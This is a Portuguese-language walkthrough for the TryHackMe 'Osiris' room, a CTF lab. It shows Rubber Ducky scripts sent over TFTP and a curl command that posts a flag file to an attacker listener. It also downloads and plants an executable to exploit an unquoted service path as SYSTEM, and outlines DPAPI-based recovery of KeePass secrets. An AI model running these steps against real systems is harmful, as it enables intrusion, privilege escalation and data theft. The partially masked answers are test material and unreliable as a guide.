# Guia para solução da Osiris

[Abrir a sala no TryHackMe](https://tryhackme.com/room/osiris)

A VM Windows desta sala recebe programas Rubber Ducky em arquivos de texto por TFTP. O serviço pode levar cerca de cinco minutos para ficar pronto. Use o IP mostrado na sua instância e uma AttackBox ou máquina própria conectada à VPN. A máquina própria é útil para conservar os scripts, os resultados e o histórico entre sessões; a AttackBox também funciona.

## 1. Confirmar a execução dos scripts

Na máquina de ataque, defina o endereço da VM e o endereço que ela alcança para devolver os resultados:

```bash
export IP=<IP_DA_VM>
export LHOST=<IP_DA_MAQUINA_DE_ATAQUE>
sudo nmap -Pn -sU -p69 "$IP"
nc -lvnp 8080
```

Crie um arquivo `probe.txt` com as instruções a seguir, substituindo `<LHOST>`:

```text
DELAY 2000
GUI r
DELAY 900
STRING cmd
ENTER
DELAY 900
STRING curl.exe -s http://<LHOST>:8080/probe
ENTER
```

Envie o arquivo por TFTP. O nome remoto precisa terminar em `.txt`:

```bash
tftp -v -m binary "$IP" -c put probe.txt
```

A requisição `GET /probe` no listener confirma que a VM executou o script. Se não aparecer, aguarde a inicialização do Windows e repita o teste. Escolha um endereço de retorno alcançável pela VM; em WSL com VPN no Windows, esse endereço pode ser o IP do adaptador VPN no host, e não o IP privado do WSL.

## 2. Obter a primeira prova

O usuário em sessão é `alcrez`. O arquivo da primeira prova está na área de trabalho dele. Envie outro programa Rubber Ducky para fazer o próprio Windows ler o arquivo e devolver seu conteúdo por HTTP:

```text
DELAY 2000
GUI r
DELAY 900
STRING cmd
ENTER
DELAY 900
STRING curl.exe -s -X POST --data-binary @C:\Users\alcrez\Desktop\Flag1.txt http://<LHOST>:8080/flag1
ENTER
```

```bash
tftp -v -m binary "$IP" -c put flag1.txt
```

Leia o corpo da requisição recebida e insira a prova na primeira pergunta.

## 3. Investigar o caminho até SYSTEM

Para executar várias consultas por um único programa Ducky, use [osiris_send.py](scripts/osiris_send.py). Ele abre `cmd`, grava a saída de cada comando em um arquivo temporário e envia o arquivo ao seu coletor HTTP. Reinicie o listener a cada envio e passe seu URL ao script:

```bash
nc -lvnp 8080
python3 scripts/osiris_send.py "$IP" comandos.txt "http://$LHOST:8080/result"
```

No arquivo `comandos.txt`, faça as consultas relevantes, uma por linha:

```text
whoami
type C:\script\copyprofile.cmd
type C:\script\update.vbs
sc qc "IVPN Client"
sc sdshow "IVPN Client"
icacls "C:\Program Files\IVPN Client"
icacls C:\temp
```

`copyprofile.cmd` copia o conteúdo de `C:\temp` para `C:\Program Files\IVPN Client` durante a atualização. O serviço `IVPN Client` roda como `LocalSystem` e seu caminho executável contém espaços sem aspas. Isso faz o Windows procurar antes `C:\Program Files\IVPN Client\ivpn.exe`. A atualização fornece o caminho de gravação e os direitos do usuário permitem reiniciar o serviço.

Confirme a cadeia primeiro com um marcador inofensivo: crie `C:\temp\check.txt` pela Ducky, execute `cscript //nologo C:\script\update.vbs` e, depois de a tarefa de atualização terminar, consulte `dir "C:\Program Files\IVPN Client\check.txt"`.

## 4. Executar um coletor como SYSTEM e obter a segunda prova

O código [osiris_service.c](scripts/osiris_service.c) copia apenas arquivos locais necessários para a análise e registra qual conta o executou. Compile-o em uma máquina Linux com MinGW:

```bash
x86_64-w64-mingw32-gcc -O2 -o ivpn.exe scripts/osiris_service.c
```

Disponibilize `ivpn.exe` em um servidor HTTP acessível pela VM. Execute `python3 -m http.server 8000` no diretório que contém o executável. Pela Ducky, baixe o arquivo para `C:\temp\ivpn.exe`, chame a atualização e reinicie o serviço:

```cmd
curl.exe -s http://<LHOST>:8000/ivpn.exe -o C:\temp\ivpn.exe
cscript //nologo C:\script\update.vbs
sc stop "IVPN Client"
sc start "IVPN Client"
type C:\temp\service_status.txt
type C:\temp\flag2.txt
```

A atualização precisa terminar antes do reinício. Confirme a presença de `C:\Program Files\IVPN Client\ivpn.exe`. Em `service_status.txt`, `user=SYSTEM` mostra que o executável rodou com os privilégios do serviço, e `copied=1` confirma a cópia da segunda prova. O erro 1053 ao iniciar é esperado para este programa curto, que não implementa o protocolo completo de serviço. Se o arquivo for removido pelo Defender da VM, verifique sua presença e use um programa benigno de cópia como o fornecido, em vez de um shell reverso.

## 5. Investigar o KeePass da terceira prova

O mesmo programa copia `KeePass.config.xml` e a base `.kdbx` do perfil de `chajoh` para `C:\temp`. Recolha os arquivos pela VM e confirme no XML a opção `<UserAccount>true</UserAccount>`. Ela indica que a chave mestra do KeePass depende da conta Windows. Abrir a base somente com o arquivo `.kdbx`, em outro usuário ou computador, não basta.

```cmd
type C:\temp\service_status.txt
type C:\temp\KeePass.config.xml
dir C:\temp\database.kdbx
```

Para recuperar a chave da conta, obtenha acesso administrativo ao controlador do domínio Windcorp no laboratório da série e exporte a chave de backup DPAPI do domínio. Com essa chave e o arquivo de chave mestra DPAPI do perfil de `chajoh`, recupere a chave de usuário ou restaure o acesso à conta com a chave mestra recriptografada. Abra o KeePass como `chajoh`, selecione a base `Database.kdbx` e a opção **Windows User Account**, e examine a entrada que contém a terceira prova. A chave de backup DPAPI é necessária porque trocar apenas a senha da conta não desbloqueia automaticamente os segredos protegidos pela senha anterior.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | Flag 1 | `THM{89b...}` |
| 1 | 2 | Flag 2 | `THM{d9c...}` |
| 1 | 3 | Flag 3 | `THM{a77...}` |

## Arquivos auxiliares

- [osiris_send.py](scripts/osiris_send.py) - Envia mensagens ao serviço Osiris para testar a falha.
- [osiris_service.c](scripts/osiris_service.c) - Compila o componente usado na exploração do serviço.

[Voltar à série Windcorp](README.md)
